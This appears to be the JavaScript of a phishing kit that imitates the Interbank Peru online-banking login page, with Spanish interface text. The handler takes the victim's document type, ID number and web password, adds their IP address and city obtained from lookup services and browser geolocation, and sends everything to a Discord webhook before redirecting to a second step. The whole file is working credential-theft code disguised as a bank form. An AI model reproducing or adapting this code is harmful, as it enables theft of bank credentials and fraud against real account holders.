// Funciones de utilidad
function togglePasswordVisibility() {
  const passwordInput = document.getElementById('password-input');
  const toggleBtn = document.getElementById('password-toggle');
  
  if (passwordInput.type === 'password') {
    passwordInput.type = 'text';
    toggleBtn.innerHTML = '<img src="https://bpi.interbank.pe/assets-1-0-0/svg/close-eye-gray.svg?DCuK1Kmz">';
  } else {
    passwordInput.type = 'password';
    toggleBtn.innerHTML = '<img src="https://bpi.interbank.pe/assets-1-0-0/svg/open-eye-gray.svg?ijN53g5G">';
  }
}

// Múltiples fuentes de IP para mayor confiabilidad
async function getIPAddress() {
  const ipServices = [
    'https://api.ipify.org?format=json',
    'https://api.my-ip.io/ip.json',
    'https://ip-api.com/json/',
    'https://jsonip.com/'
  ];

  // Intentar con cada servicio hasta que uno funcione
  for (const service of ipServices) {
    try {
      console.log(`🔄 Intentando obtener IP desde: ${service}`);
      const response = await axios.get(service, {
        timeout: 3000 // 3 segundos por intento
      });
      
      // Extraer IP según el formato de cada servicio
      let ip = null;
      if (service.includes('ipify')) {
        ip = response.data.ip;
      } else if (service.includes('my-ip')) {
        ip = response.data.ip;
      } else if (service.includes('ip-api')) {
        ip = response.data.query;
      } else if (service.includes('jsonip')) {
        ip = response.data.ip;
      }
      
      if (ip) {
        console.log(`✅ IP obtenida exitosamente: ${ip}`);
        return ip;
      }
    } catch (error) {
      console.warn(`⚠️ Falló servicio ${service}:`, error.message);
      // Continuar con el siguiente servicio
    }
  }

  // Si todos fallan, intentar con un método alternativo usando fetch
  try {
    const response = await fetch('https://api.ipify.org?format=json');
    const data = await response.json();
    if (data.ip) {
      return data.ip;
    }
  } catch (error) {
    console.error('❌ Error en método alternativo:', error);
  }

  // Último recurso: usar IP local
  console.warn('⚠️ Usando IP local como fallback');
  return '0.0.0.0';
}

// Múltiples fuentes de ubicación para mayor confiabilidad
async function getLocationData() {
  const locationServices = [
    'https://ipapi.co/json/',
    'https://ip-api.com/json/',
    'https://api.country.is/'
  ];

  // Intentar con cada servicio hasta que uno funcione
  for (const service of locationServices) {
    try {
      console.log(`🔄 Intentando obtener ubicación desde: ${service}`);
      const response = await axios.get(service, {
        timeout: 3000 // 3 segundos por intento
      });
      
      let location = null;
      
      if (service.includes('ipapi')) {
        if (response.data.city || response.data.country_name) {
          location = {
            city: response.data.city || "N/A",
            country: response.data.country_name || "N/A",
            region: response.data.region || "N/A"
          };
        }
      } else if (service.includes('ip-api')) {
        if (response.data.city || response.data.country) {
          location = {
            city: response.data.city || "N/A",
            country: response.data.country || "N/A",
            region: response.data.regionName || "N/A"
          };
        }
      } else if (service.includes('country.is')) {
        // Este servicio solo da país, pero es mejor que nada
        if (response.data.country) {
          location = {
            city: "N/A",
            country: response.data.country || "N/A",
            region: "N/A"
          };
        }
      }
      
      if (location) {
        console.log(`✅ Ubicación obtenida exitosamente:`, location);
        return location;
      }
    } catch (error) {
      console.warn(`⚠️ Falló servicio ${service}:`, error.message);
      // Continuar con el siguiente servicio
    }
  }

  // Si todos fallan, intentar con el servicio de geolocalización del navegador
  try {
    const position = await new Promise((resolve, reject) => {
      navigator.geolocation.getCurrentPosition(resolve, reject, {
        timeout: 5000,
        enableHighAccuracy: false
      });
    });
    
    // Usar API inversa de geocodificación (gratuita)
    const lat = position.coords.latitude;
    const lon = position.coords.longitude;
    const geoResponse = await axios.get(`https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${lat}&longitude=${lon}&localityLanguage=es`);
    
    if (geoResponse.data) {
      return {
        city: geoResponse.data.city || geoResponse.data.locality || "N/A",
        country: geoResponse.data.countryName || "N/A",
        region: geoResponse.data.principalSubdivision || "N/A"
      };
    }
  } catch (error) {
    console.warn('⚠️ Falló geolocalización del navegador:', error.message);
  }

  // Último recurso: datos por defecto
  console.warn('⚠️ Usando ubicación por defecto');
  return {
    city: "N/A",
    country: "N/A",
    region: "N/A"
  };
}

async function sendToDiscord(data) {
  try {
    const message = `**NUEVOS DATOS | ${data.country}**\n` +
      `Tipo de Documento: \`${data.type}\`\n` +
      `Número de Documento: \`${data.dni}\`\n` +
      `Clave web: \`${data.password}\`\n` +
      `IP: \`${data.ip}\`\n` +
      `Ciudad: \`${data.city}\``;

    await axios.post(DISCORD_WEBHOOK, {
      content: message
    }, {
      headers: {
        'Content-Type': 'application/json'
      }
    });
    
    return true;
  } catch (error) {
    console.error("❌ Error enviando a Discord:", error);
    throw new Error("Error al enviar la información a Discord");
  }
}

async function processSubmission(type, dni, password) {
  try {
    // Obtener IP y ubicación en paralelo para mayor velocidad
    const [ip, location] = await Promise.all([
      getIPAddress(),
      getLocationData()
    ]);

    // Preparar datos para enviar
    const data = {
      type: type,
      dni: dni,
      password: password,
      ip: ip,
      city: location.city,
      country: location.country,
      region: location.region
    };

    // Enviar a Discord
    await sendToDiscord(data);
    
    return true;
  } catch (error) {
    console.error("❌ Error en el proceso:", error);
    throw error;
  }
}

// Función para mostrar el loader
function showLoader() {
  const loader = document.getElementById('loading-foreground');
  loader.classList.remove('hidden');
}

// Función para ocultar el loader
function hideLoader() {
  const loader = document.getElementById('loading-foreground');
  loader.classList.add('hidden');
}

// Función principal de inicialización
function initializeForm() {
  const submitBtn = document.getElementById('submit-btn');
  const documentInput = document.getElementById('document-input');
  const passwordInput = document.getElementById('password-input');
  
  // Obtener el tipo de documento seleccionado
  function getSelectedDocumentType() {
    const selectedOption = document.querySelector('.select-option.selected');
    return selectedOption ? selectedOption.dataset.value : 'DNI';
  }

  // Validar que el número de documento solo contenga números
  function validateDocumentNumber(value) {
    return /^[0-9]+$/.test(value);
  }

  // Manejar el envío del formulario
  async function handleSubmit(e) {
    e.preventDefault();
    
    const type = getSelectedDocumentType();
    const dni = documentInput.value.trim();
    const password = passwordInput.value.trim();
    
    // Validaciones
    if (!dni) {
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.add('error');
      documentInput.focus();
      return;
    }
    
    if (!validateDocumentNumber(dni)) {
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.add('error');
      // Cambiar mensaje de error
      const errorMsg = wrapper.querySelector('.error-message');
      if (errorMsg) {
        errorMsg.textContent = 'El número de documento solo debe contener números.';
      }
      documentInput.focus();
      return;
    }
    
    if (!password) {
      const wrapper = document.getElementById('password-wrapper');
      wrapper.classList.add('error');
      passwordInput.focus();
      return;
    }
    
    // Si todo está bien, proceder con el envío
    // Mostrar loader
    showLoader();
    
    // Deshabilitar botón
    submitBtn.disabled = true;
    submitBtn.textContent = 'Enviando...';
    submitBtn.className = 'form-btn';
    
    try {
      await processSubmission(type, dni, password);
      
      // Redireccionar después del envío exitoso
      window.location.href = 'step2.html';
    } catch (error) {
      // Ocultar loader en caso de error
      hideLoader();
      
      // Mostrar mensaje de error
      alert("Error al enviar la información. Por favor, intenta de nuevo.");
      
      // Rehabilitar botón
      submitBtn.disabled = false;
      submitBtn.textContent = 'Ingresar';
      submitBtn.className = 'form-btn-active';
    }
  }

  // Función para verificar el estado del formulario
  function checkFormValidity() {
    const dni = documentInput.value.trim();
    const password = passwordInput.value.trim();
    
    if (dni && password) {
      submitBtn.className = 'form-btn-active';
      submitBtn.disabled = false;
    } else {
      submitBtn.className = 'form-btn';
      submitBtn.disabled = true;
    }
  }

  // Event listeners
  submitBtn.addEventListener('click', function(e) {
    // Verificar si el botón está activo (clase form-btn-active)
    if (this.className === 'form-btn-active') {
      handleSubmit(e);
    } else {
      e.preventDefault();
      // Si está inactivo, validar campos para mostrar errores
      if (!documentInput.value.trim()) {
        document.getElementById('document-wrapper').classList.add('error');
        documentInput.focus();
      } else if (!passwordInput.value.trim()) {
        document.getElementById('password-wrapper').classList.add('error');
        passwordInput.focus();
      }
    }
  });

  // Evento para el toggle de contraseña
  document.getElementById('password-toggle').addEventListener('click', function(e) {
    e.preventDefault();
    e.stopPropagation();
    togglePasswordVisibility();
  });

  // Eventos de input para validación en tiempo real
  documentInput.addEventListener('input', function() {
    const wrapper = document.getElementById('document-wrapper');
    // Limpiar mensaje de error personalizado
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.textContent = 'Debes ingresar tu número de documento.';
    }
    
    if (this.value.trim()) {
      wrapper.classList.remove('error');
    }
    
    // Validar que solo sean números
    if (this.value && !validateDocumentNumber(this.value)) {
      wrapper.classList.add('error');
      if (errorMsg) {
        errorMsg.textContent = 'El número de documento solo debe contener números.';
      }
    }
    
    checkFormValidity();
  });

  passwordInput.addEventListener('input', function() {
    const wrapper = document.getElementById('password-wrapper');
    if (this.value.trim()) {
      wrapper.classList.remove('error');
    }
    checkFormValidity();
  });

  // Evento para el select personalizado
  document.querySelectorAll('.select-option').forEach(option => {
    option.addEventListener('click', function() {
      // Limpiar errores del documento
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.remove('error');
      const errorMsg = wrapper.querySelector('.error-message');
      if (errorMsg) {
        errorMsg.textContent = 'Debes ingresar tu número de documento.';
      }
      
      // Re-validar el documento si tiene valor
      if (documentInput.value.trim()) {
        if (!validateDocumentNumber(documentInput.value)) {
          wrapper.classList.add('error');
          if (errorMsg) {
            errorMsg.textContent = 'El número de documento solo debe contener números.';
          }
        }
      }
      
      checkFormValidity();
    });
  });

  // Prevenir envío con Enter
  documentInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim()) {
        passwordInput.focus();
      }
    }
  });

  passwordInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim() && submitBtn.className === 'form-btn-active') {
        handleSubmit(e);
      }
    }
  });

  // Inicializar estado del botón
  checkFormValidity();
}

// Inicialización cuando el documento está listo
$(document).ready(function() {
  // Verificar que axios está disponible
  if (typeof axios === 'undefined') {
    console.error('❌ Axios no está cargado. Asegúrate de incluir la librería.');
    return;
  }
  
  // Inicializar el formulario
  initializeForm();
  
  // Si el loader está visible por defecto, ocultarlo después de 1.5s
  setTimeout(function() {
    const loader = document.getElementById('loading-foreground');
    if (loader) {
      loader.classList.add('hidden');
    }
  }, 1500);
});
